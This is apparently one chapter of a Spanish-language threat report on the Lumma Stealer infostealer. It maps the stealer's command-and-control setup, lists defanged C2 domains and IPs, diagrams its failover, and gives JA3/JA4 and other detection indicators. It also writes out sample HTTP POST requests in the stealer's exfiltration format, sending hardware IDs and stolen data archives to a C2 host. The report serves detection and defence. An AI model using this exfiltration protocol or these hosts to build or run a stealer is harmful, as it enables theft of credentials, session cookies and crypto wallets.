# Analisis de Infraestructura C2: Lumma Stealer

---

## 1. Arquitectura de Comunicacion

### 1.1 Vision General

```
+-------------------+          +------------------+          +-------------------+
|   SISTEMA         |  HTTPS   |   DOMINIOS C2    |          |   PANEL ADMIN     |
|   INFECTADO       | -------> |   (.su / .shop)  | -------> |   (Operador)      |
|                   |  POST    |                  |          |                   |
|  BitLockerToGo.exe|  /sawo   |  Rotacion rapida |          |  Dashboard        |
|  (proceso         |          |  entre dominios  |          |  Logs robados     |
|   inyectado)      |          |  look-alike      |          |  Estadisticas     |
+-------------------+          +------------------+          +-------------------+
        |                              |
        | wininet.dll                  | DNS
        | TLS 1.2                      | Resolucion a IPs
        |                              | compartidas
        v                              v
   Exfiltracion               +------------------+
   de datos                   |   HOSTING         |
   comprimidos                |   Mismo ASN/      |
   y cifrados                 |   cluster IP      |
                              +------------------+
```

### 1.2 Protocolo de Comunicacion

| Parametro | Valor |
|-----------|-------|
| **Capa de transporte** | TLS 1.2 (HTTPS) / HTTP plano |
| **Metodo HTTP** | POST |
| **Endpoints** | `/sawo` (dominios .su) / `/c2sock` (IPs directas) |
| **Content-Type** | `multipart/form-data` / `application/x-www-form-urlencoded` |
| **Biblioteca** | `wininet.dll` (Windows Internet API) |
| **User-Agent** | `Tesla Browser` (variante Pure Crypter) |

---

## 2. Dominios C2

### 2.1 Dominios TLD .shop

Utilizados en la campana documentada por CYFIRMA:

| Dominio | IPs Asociadas |
|---------|--------------|
| `alcojoldwograpciw[.]shop` | 172.67.157.23, 104.21.48.243 |
| `productivelookewr[.]shop` | 172.67.157.23, 104.21.48.243 |
| `tolerateilusidjukl[.]shop` | 172.67.157.23, 104.21.48.243 |
| `shatterbreathepsw[.]shop` | 172.67.157.23, 104.21.48.243 |
| `shortsvelventysjo[.]shop` | 172.67.157.23, 104.21.48.243 |
| `liabilitynighstjsko[.]shop` | 172.67.157.23, 104.21.48.243 |
| `demonstationfukewko[.]shop` | 172.67.157.23, 104.21.48.243 |

**Observacion:** Todos los dominios .shop resuelven a las mismas 2 IPs, sugiriendo uso de CDN/proxy inverso compartido.

### 2.2 Dominios TLD .su

Utilizados en campanas documentadas por HPE Airheads:

| Dominio | IP Asociada |
|---------|------------|
| `consnbx[.]su` | 134.209.165.152 |
| `sirhirssg[.]su` | - |
| `prebwle[.]su` | - |
| `cerasatvf[.]su` | - |
| `averiryvx[.]su` | - |
| `acrislegt[.]su` | - |
| `diadtuky[.]su` | - |
| `rhussois[.]su` | - |
| `todoexy[.]su` | - |

### 2.3 Patrones de Nomenclatura

**Dominios .shop:**
- Nombres largos compuestos de palabras inglesas semi-aleatorias
- Sufijo "wr", "wko", "jo", "sw" comun
- Patron: `[palabras-concatenadas][sufijo-corto].shop`

**Dominios .su:**
- Nombres cortos pseudo-aleatorios (5-9 caracteres)
- Sin patron linguistico claro
- Patron: `[cadena-aleatoria].su`

---

## 3. Direcciones IP del C2

### 3.1 Infraestructura de Dominios .shop

| IP | Funcion | Notas |
|----|---------|-------|
| `172.67.157.23` | CDN/Proxy inverso | Compartida por multiples dominios .shop |
| `104.21.48.243` | CDN/Proxy inverso | Compartida por multiples dominios .shop |

### 3.2 Infraestructura Directa (Caso YouTubers)

| IP | Puerto | Endpoint | Funcion |
|----|--------|----------|---------|
| `77.73.134.68` | 80 | `/c2sock` | C2 primario |
| `45.9.74.78` | 80 | `/c2sock` | C2 secundario |
| `195.123.226.91` | 80 | `/c2sock` | C2 de respaldo |
| `144.76.173.247` | 80 | `/c2sock` | C2 de respaldo |
| `217.12.206.197` | 80 | `/c2sock` | C2 de respaldo |
| `195.123.226.167` | 80 | `/c2sock` | C2 de respaldo |

### 3.3 Infraestructura del Codigo Fuente (ReconCore)

| IP | Funcion |
|----|---------|
| `195.123.226.91` | IP hardcodeada en el codigo fuente |

### 3.4 Infraestructura de Dominios .su

| IP | Dominio Asociado |
|----|-----------------|
| `134.209.165.152` | consnbx[.]su |

---

## 4. Mecanismo de Failover

### 4.1 Rotacion de Dominios

Lumma implementa un mecanismo de failover basado en rotacion de dominios:

```
Intento de conexion:
    |
    v
[Dominio 1] -> Exito? -> SI -> Exfiltrar datos
    |                     |
    NO                    FIN
    |
    v
[Dominio 2] -> Exito? -> SI -> Exfiltrar datos
    |                     |
    NO                    FIN
    |
    v
[Dominio 3] -> Exito? -> SI -> Exfiltrar datos
    |                     |
    NO                    FIN
    |
    v
[...continua con lista de dominios]
    |
    v
[IP directa como ultimo recurso]
```

### 4.2 Resiliencia

| Caracteristica | Detalle |
|----------------|---------|
| **Numero de dominios** | 7-9+ por campana |
| **TLDs multiples** | .shop, .su (diversificacion) |
| **IPs compartidas** | CDN/hosting compartido dificulta bloqueo por IP |
| **Registro rapido** | Dominios nuevos registrados cuando otros caen |
| **Mismo ASN/cluster** | Dominios resuelven a IPs en la misma infraestructura |

---

## 5. Protocolo de Exfiltracion

### 5.1 Estructura del Paquete de Datos

```
+------------------------------------------+
| PAQUETE DE EXFILTRACION                  |
|------------------------------------------|
| hwid: [Hardware ID del sistema]          |
| pid:  [Packet ID / Identificador unico] |
| lid:  [ID del operador/atacante]         |
|------------------------------------------|
| DATOS ROBADOS (comprimidos):             |
|   |-- Credenciales de navegadores        |
|   |-- Cookies de sesion                  |
|   |-- Datos de wallets cripto            |
|   |-- Extensiones 2FA                    |
|   |-- Archivos encontrados              |
|   |-- Info del sistema                   |
|   +-- Listado de procesos               |
+------------------------------------------+
```

### 5.2 Formato de Transmision

**Variante 1: multipart/form-data**
```http
POST /sawo HTTP/1.1
Host: consnbx.su
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary[random]

------WebKitFormBoundary[random]
Content-Disposition: form-data; name="hwid"

ABC123DEF456
------WebKitFormBoundary[random]
Content-Disposition: form-data; name="pid"

PKT_001
------WebKitFormBoundary[random]
Content-Disposition: form-data; name="lid"

OPERATOR_X
------WebKitFormBoundary[random]
Content-Disposition: form-data; name="file"; filename="data.zip"
Content-Type: application/octet-stream

[datos binarios comprimidos]
------WebKitFormBoundary[random]--
```

**Variante 2: application/x-www-form-urlencoded**
```http
POST /sawo HTTP/1.1
Host: consnbx.su
Content-Type: application/x-www-form-urlencoded

hwid=ABC123DEF456&pid=PKT_001&lid=OPERATOR_X&data=[base64-encoded-data]
```

### 5.3 TLS Fingerprinting

| Fingerprint | Valor | Uso |
|-------------|-------|-----|
| **JA3** | `a0e9f5d64349fb13191bc781f81f42e1` | Identificacion del cliente TLS de Lumma |
| **JA4** | `t12d190800_d83cc789557e_7af1ed941c26` | Version extendida del fingerprint |

**Utilidad para deteccion:** Estos fingerprints pueden usarse en sistemas de monitoreo de red (como Zeek/Bro, Suricata, o plataformas NDR) para detectar comunicaciones de Lumma incluso cuando se usan nuevos dominios.

---

## 6. Panel de Administracion

### 6.1 Funcionalidades del Panel

```
+-------------------------------------------------------+
|               LUMMA STEALER - ADMIN PANEL              |
|-------------------------------------------------------|
|                                                       |
|  [Dashboard]                                          |
|  +-- Mapa geografico de infecciones                   |
|  +-- Estadisticas en tiempo real                      |
|  +-- Nuevas infecciones hoy                           |
|                                                       |
|  [Logs]                                               |
|  +-- Listado de logs por bot                          |
|  +-- Filtrado por pais                                |
|  +-- Filtrado por tipo de dato                        |
|  +-- Descarga de logs individuales                    |
|  +-- Descarga masiva                                  |
|                                                       |
|  [Estadisticas]                                       |
|  +-- Dano por pais                                    |
|  +-- Estado de infeccion                              |
|  +-- Numero de articulos robados                      |
|  +-- Tendencias temporales                            |
|                                                       |
|  [Configuracion]                                      |
|  +-- Dominios C2 activos                              |
|  +-- Reglas de recoleccion                            |
|  +-- Filtros de datos                                 |
|                                                       |
+-------------------------------------------------------+
```

### 6.2 Datos Disponibles para el Operador

| Dato | Formato |
|------|---------|
| Credenciales de navegador | Texto plano (descifradas) |
| Cookies de sesion | Formato compatible con cookie importers |
| Datos de wallets | Claves privadas, seeds, archivos de configuracion |
| Informacion del sistema | HWID, nombre, usuario, OS, IP |
| Historial de navegacion | URLs y timestamps |
| Datos de extensiones 2FA | Seeds TOTP, configuraciones |

---

## 7. Evolucion de la Infraestructura

### 7.1 Timeline

| Fecha | Evento |
|-------|--------|
| **Agosto 2022** | Primera aparicion de Lumma Stealer |
| **2023** | Expansion de operaciones, ataque a YouTubers |
| **2024** | Multiples campanas con dominios .shop y .su |
| **Mayo 2025** | Disrupcion coordinada: ~2,300 dominios incautados |
| **Junio 2025** | Resurgimiento con infraestructura nueva y mas sigilosa |
| **2026** | Continua activo con al menos 6 versiones rastreadas |

### 7.2 Cambios Entre Versiones

| Aspecto | Evolucion |
|---------|-----------|
| **URIs** | Cambios en endpoints (no solo /sawo) |
| **Formatos POST** | Alternancia entre multipart y urlencoded |
| **Dominios** | Nuevos TLDs y patrones de nomenclatura |
| **Evasion** | Syscalls indirectos (v4+), unhooking mejorado |
| **Distribucion** | De phishing a malvertising, ClickFix, abuso de GitHub |

### 7.3 Post-Disrupcion (Mayo 2025)

Tras la incautacion de ~2,300 dominios:

- **Resurgimiento en semanas**, no meses
- Infraestructura **mas sigilosa** y distribuida
- Metodos de distribucion **mas discretos**
- Ecosistema de afiliados **mantenido** a pesar de la disrupcion
- Rotacion de infraestructura **mas rapida**

---

## 8. Deteccion de Infraestructura C2

### 8.1 Indicadores de Alta Confianza

| Indicador | Tipo | Confianza |
|-----------|------|-----------|
| HTTPS POST a `/sawo` en dominios .su | Red | Alta |
| HTTP POST a `/c2sock` en IPs conocidas | Red | Alta |
| JA3 hash `a0e9f5d64349fb13191bc781f81f42e1` | Red | Alta |
| Dominio .su recien registrado con POST multipart | Red | Alta |
| User-Agent "Tesla Browser" | Red | Media-Alta |

### 8.2 Indicadores de Media Confianza

| Indicador | Tipo | Confianza |
|-----------|------|-----------|
| Rotacion rapida entre dominios en mismo ASN | Red | Media |
| POST multipart/form-data a endpoint no categorizado | Red | Media |
| HTTPS outbound desde proceso no-navegador | Host/Red | Media |

### 8.3 Recomendaciones de Monitoreo

1. Implementar deteccion de JA3/JA4 en NDR/IDS
2. Monitorizar resoluciones DNS a dominios .su
3. Alertar sobre POST multipart a endpoints desconocidos
4. Correlacionar trafico saliente con edad de dominio
5. Inspeccionar certificados TLS de dominios .su/.shop

---

[<< Anterior: Defensa y Mitigacion](07-defensa-y-mitigacion.md) | [Volver al inicio](../README.md) | [Siguiente: Analisis Codigo Fuente >>](09-analisis-codigo-fuente.md)
